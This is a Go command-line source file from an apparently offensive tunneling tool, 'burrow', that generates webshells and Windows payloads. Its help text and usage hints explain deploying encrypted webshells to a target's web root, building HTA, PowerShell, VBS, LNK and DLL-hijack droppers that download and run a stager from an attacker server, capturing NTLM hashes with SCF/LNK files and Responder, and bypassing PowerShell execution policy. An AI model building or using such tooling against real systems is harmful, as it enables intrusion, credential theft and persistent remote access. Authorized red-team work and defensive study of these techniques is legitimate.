package cmd

import (
	"fmt"
	"os"
	"strings"

	"github.com/loudmumble/burrow/internal/httptunnel/webshell"
	"github.com/loudmumble/burrow/internal/payload"
	"github.com/spf13/cobra"
)

var generateCmd = &cobra.Command{
	Use:   "generate",
	Short: "Generate deployable payloads and tunnel components",
	Long:  `Generate deployable payloads and tunnel components such as webshells and droppers.`,
}

var generateWebshellCmd = &cobra.Command{
	Use:   "webshell",
	Short: "Generate tunnel webshell (PHP/ASPX/JSP)",
	Long: `Generate a webshell that implements the tunnel protocol.

Default (pivotnacci-style): AES-256-GCM encryption, commands in encrypted
  cookies, HTML-wrapped responses, always 200 OK — no detectable query strings.

Deploy the generated file to the target's web root, then connect with:
  burrow tunnel client -c https://target/shell.php -k <key>

Legacy mode (--basic, neo-reGeorg-style): XOR encryption, ?cmd= query params,
X-Token auth header.

NOTE: ASPX secure mode requires .NET Core 3.0+ / .NET 5+.
      PHP webshells require a single-worker or sticky-session PHP-FPM setup
      to maintain socket persistence across requests.

Examples:
  burrow generate webshell --format php --key s3cret -o tunnel.php
  burrow generate webshell --format aspx --key s3cret -o tunnel.aspx
  burrow generate webshell --format jsp --key s3cret -o tunnel.jsp
  burrow generate webshell --format php --key s3cret --basic -o tunnel.php`,
	Example: `  burrow generate webshell -f php -k s3cret -o tunnel.php
  burrow generate webshell -f aspx -k s3cret -o tunnel.aspx
  burrow generate webshell -f jsp -k s3cret -o tunnel.jsp
  burrow generate webshell -f php -k s3cret --basic -o tunnel.php`,
	Run: func(cmd *cobra.Command, args []string) {
		format, _ := cmd.Flags().GetString("format")
		key, _ := cmd.Flags().GetString("key")
		output, _ := cmd.Flags().GetString("output")
		basic, _ := cmd.Flags().GetBool("basic")
		secure := !basic

		cfg := webshell.Config{
			Format: webshell.Format(format),
			Key:    key,
			Secure: secure,
		}

		result, err := webshell.Generate(cfg)
		if err != nil {
			fmt.Fprintf(os.Stderr, "[!] Error: %v\n", err)
			os.Exit(1)
		}

		if output != "" {
			if err := os.WriteFile(output, []byte(result), 0644); err != nil {
				fmt.Fprintf(os.Stderr, "[!] Error writing file: %v\n", err)
				os.Exit(1)
			}
			mode := "secure"
			if !secure {
				mode = "basic"
			}
			fmt.Printf("[*] Webshell written to %s (%d bytes) [%s mode]\n", output, len(result), mode)
			fmt.Printf("[*] Connect with: burrow tunnel client -c <url>/%s -k %s [-l 127.0.0.1:1080]\n", output, key)
		} else {
			fmt.Print(result)
		}
	},
}

var generatePayloadCmd = &cobra.Command{
	Use:   "payload",
	Short: "Generate deployment payload (HTA/BAT/PS1/VBS/LNK/SCF/DLL/BIN)",
	Long: `Generate a deployment payload that downloads and executes the burrow stager.

Payload types:
  hta  - HTML Application (run via mshta.exe or double-click)
  bat  - Batch script (run via cmd.exe)
  ps1  - PowerShell script (in-memory download and execute)
  vbs  - VBScript (run via wscript.exe or cscript.exe)
  lnk  - Windows shortcut (execution or hash capture via icon UNC path)
  scf  - Shell Command File (NTLM hash capture when browsed in Explorer)
  dll  - DLL hijack payload (drop in application directory, auto-executes stager)

bin  - Shellcode EXE payload (standalone executable with embedded or downloaded stager)

For hta/bat/ps1/vbs/lnk: --server is required (burrow agent callback address).
For scf: --callback is required (IP for NTLM hash capture via Responder).
For lnk: --server for execution, --callback for hash capture, or both.
For dll: --server (download mode) or --embed (embedded stager) is required.
For bin: --server (download mode) or --embed (embedded stager) is required.

Use --embed to embed a stager binary directly in the payload (no download needed).
Use --stager to reference a stager binary for download-based payloads.

DLL hijack payloads:
  The DLL type generates a Windows DLL that spawns a background thread on load.
  In download mode (--server): the DLL downloads the stager from the specified
  URL and executes it. In embedded mode (--embed): the DLL extracts and runs
  the embedded stager binary. Drop the DLL in the target application's directory
  renamed to match a DLL the application loads (e.g., version.dll).

  Common DLL hijack targets: version.dll, dbghelp.dll, msi.dll

Examples:
  # HTA dropper (downloads stager from attacker HTTP)
  burrow generate payload --type hta --server 10.0.0.1:11601 --fp AB:CD:EF:01:23:45:67:89 -o payload.hta

  # PowerShell in-memory dropper with embedded stager
  burrow generate payload --type ps1 --server 10.0.0.1:11601 --embed build/stager-windows-amd64.exe -o payload.ps1

  # SCF for NTLM hash capture (drop in SMB share)
  burrow generate payload --type scf --callback 10.0.0.1 -o capture.scf

  # LNK for hash capture only
  burrow generate payload --type lnk --callback 10.0.0.1 -o Documents.lnk

  # LNK for execution + hash capture
  burrow generate payload --type lnk --server 10.0.0.1:11601 --fp AB:CD:EF --callback 10.0.0.1 -o Documents.lnk

  # DLL hijack (download mode) — rename to version.dll and drop in app directory
  burrow generate payload --type dll --server 10.0.0.1:11601 --dll-name version.dll -o version.dll

  # DLL hijack (embedded stager) — no HTTP server needed
  burrow generate payload --type dll --embed build/stager-windows-amd64.exe --dll-name version.dll -o version.dll

  # BIN shellcode EXE (embedded stager) — standalone executable
  burrow generate payload --type bin --embed build/stager-windows-amd64.exe -o payload.exe

  # BIN shellcode EXE (download mode) — downloads stager from server
  burrow generate payload --type bin --server 10.0.0.1:11601 -o payload.exe`,
	Example: `  burrow generate payload --type hta --server 10.0.0.1:11601 --fp AB:CD:EF -o payload.hta
  burrow generate payload --type ps1 --server 10.0.0.1:11601 --embed stager.exe -o payload.ps1
  burrow generate payload --type scf --callback 10.0.0.1 -o capture.scf
  burrow generate payload --type lnk --callback 10.0.0.1 -o Documents.lnk
  burrow generate payload --type dll --server 10.0.0.1:11601 --dll-name version.dll -o version.dll
  burrow generate payload --type dll --embed stager.exe --dll-name dbghelp.dll -o dbghelp.dll
  burrow generate payload --type bin --embed stager.exe -o payload.exe
  burrow generate payload --type bin --server 10.0.0.1:11601 -o payload.exe`,
	Run: func(cmd *cobra.Command, args []string) {
		ptype, _ := cmd.Flags().GetString("type")
		server, _ := cmd.Flags().GetString("server")
		fp, _ := cmd.Flags().GetString("fp")
		transport, _ := cmd.Flags().GetString("transport")
		noTLS, _ := cmd.Flags().GetBool("no-tls")
		callback, _ := cmd.Flags().GetString("callback")
		download, _ := cmd.Flags().GetString("download")
		embed, _ := cmd.Flags().GetString("embed")
		stager, _ := cmd.Flags().GetString("stager")
		output, _ := cmd.Flags().GetString("output")
		dllName, _ := cmd.Flags().GetString("dll-name")

		cfg := payload.Config{
			Type:        payload.PayloadType(ptype),
			Server:      server,
			Fingerprint: fp,
			Transport:   transport,
			NoTLS:       noTLS,
			Callback:    callback,
			Download:    download,
			Embed:       embed,
			Stager:      stager,
			Output:      output,
			DLLName:     dllName,
		}

		data, err := payload.Generate(cfg)
		if err != nil {
			fmt.Fprintf(os.Stderr, "[!] Error: %v\n", err)
			os.Exit(1)
		}

		if output != "" {
			if err := os.WriteFile(output, data, 0755); err != nil {
				fmt.Fprintf(os.Stderr, "[!] Error writing file: %v\n", err)
				os.Exit(1)
			}
			fmt.Printf("[*] Payload written to %s (%d bytes)\n", output, len(data))
			printUsageHint(cfg, output)
		} else {
			os.Stdout.Write(data)
		}
	},
}

func printUsageHint(cfg payload.Config, filename string) {
	switch cfg.Type {
	case payload.TypeSCF:
		fmt.Printf("[*] Drop in SMB share — triggers NTLM auth to %s when browsed in Explorer\n", cfg.Callback)
		fmt.Printf("[*] Run Responder on %s: sudo responder -I <interface>\n", cfg.Callback)
	case payload.TypeLNK:
		if cfg.Callback != "" && cfg.Server != "" {
			fmt.Printf("[*] LNK executes stager AND captures NTLM hash via icon path to %s\n", cfg.Callback)
		} else if cfg.Server != "" {
			fmt.Printf("[*] LNK executes stager callback to %s\n", cfg.Server)
		} else {
			fmt.Printf("[*] LNK captures NTLM hash via icon path to %s\n", cfg.Callback)
		}
		fmt.Printf("[*] Drop %s in SMB share — triggered when user browses or double-clicks\n", filename)
	case payload.TypeDLL:
		if cfg.Server != "" {
			dlURL := cfg.Download
			if dlURL == "" {
				host := cfg.Server
				if idx := strings.LastIndex(cfg.Server, ":"); idx != -1 {
					host = cfg.Server[:idx]
				}
				dlURL = fmt.Sprintf("http://%s/stager.exe", host)
			}
			fmt.Printf("[*] DLL hijack payload — download mode (downloads stager from %s)\n", dlURL)
			fmt.Printf("[*] Drop in application directory as %s\n", cfg.DLLName)
		} else {
			fmt.Printf("[*] DLL hijack payload — embedded mode (stager embedded in DLL)\n")
			fmt.Printf("[*] Drop in application directory as %s\n", cfg.DLLName)
		}
		fmt.Printf("[*] Common DLL hijack targets: version.dll, dbghelp.dll, msi.dll\n")
	case payload.TypeBIN:
		if cfg.Server != "" {
			dlURL := cfg.Download
			if dlURL == "" {
				host := cfg.Server
				if idx := strings.LastIndex(cfg.Server, ":"); idx != -1 {
					host = cfg.Server[:idx]
				}
				dlURL = fmt.Sprintf("http://%s/stager.exe", host)
			}
			fmt.Printf("[*] Shellcode EXE payload — download mode (downloads stager from %s)\n", dlURL)
			fmt.Printf("[*] Deploy and execute directly: %s\n", filename)
		} else {
			fmt.Printf("[*] Shellcode EXE payload — embedded mode (stager embedded in EXE)\n")
			fmt.Printf("[*] Deploy and execute directly: %s\n", filename)
			fmt.Printf("[*] Or serve via HTTP and download to target\n")
		}
	case payload.TypePS1:
		fmt.Printf("[*] Execute: powershell -ExecutionPolicy Bypass -File %s\n", filename)
		if cfg.Embed != "" {
			fmt.Printf("[*] Embedded stager: no download needed, agent connects to %s at runtime\n", cfg.Server)
		}
	case payload.TypeBAT:
		fmt.Printf("[*] Execute: %s or via cmd.exe /c %s\n", filename, filename)
	case payload.TypeVBS:
		fmt.Printf("[*] Execute: wscript %s or cscript //nologo %s\n", filename, filename)
	}

	if cfg.Server != "" && cfg.Type != payload.TypeSCF {
		fmt.Printf("[*] Agent will connect to: %s\n", cfg.Server)
		if cfg.Fingerprint != "" {
			fmt.Printf("[*] TLS fingerprint: %s\n", cfg.Fingerprint)
		}
		if cfg.NoTLS {
			fmt.Printf("[*] TLS disabled (--no-tls)\n")
		}
		if strings.HasPrefix(cfg.Transport, "ws") {
			fmt.Printf("[*] Transport: %s\n", cfg.Transport)
		}
	}
}

func init() {
	rootCmd.AddCommand(generateCmd)
	generateCmd.AddCommand(generateWebshellCmd)
	generateCmd.AddCommand(generatePayloadCmd)

	generateWebshellCmd.Flags().StringP("format", "f", "", "Webshell format: php, aspx, or jsp")
	generateWebshellCmd.Flags().StringP("key", "k", "", "Shared encryption/authentication key")
	generateWebshellCmd.Flags().StringP("output", "o", "", "Output file path (default: stdout)")
	generateWebshellCmd.Flags().BoolP("basic", "B", false, "Generate basic (legacy neo-reGeorg-style) webshell instead of secure default")
	generateWebshellCmd.MarkFlagRequired("format")

	generatePayloadCmd.Flags().StringP("type", "t", "", "Payload type: hta, bat, ps1, vbs, lnk, scf, dll, bin")
	generatePayloadCmd.Flags().String("server", "", "Burrow server address for agent callback (host:port)")
	generatePayloadCmd.Flags().String("fp", "", "Server TLS fingerprint for verification")
	generatePayloadCmd.Flags().String("transport", "raw", "Transport protocol for agent callback (raw, ws)")
	generatePayloadCmd.Flags().Bool("no-tls", false, "Disable TLS for agent callback")
	generatePayloadCmd.Flags().String("callback", "", "IP[:port] for NTLM hash capture (SCF/LNK icon path)")
	generatePayloadCmd.Flags().String("download", "", "URL to download stager binary from (default: http://<server-host>/stager.exe)")
	generatePayloadCmd.Flags().String("embed", "", "Path to stager binary to embed in payload (base64)")
	generatePayloadCmd.Flags().String("stager", "", "Path to stager binary for download-and-execute mode")
	generatePayloadCmd.Flags().StringP("output", "o", "", "Output file path (default: stdout)")
	generatePayloadCmd.Flags().String("dll-name", "", "Output filename for DLL payloads (e.g., version.dll, dbghelp.dll)")
	generatePayloadCmd.MarkFlagRequired("type")
}
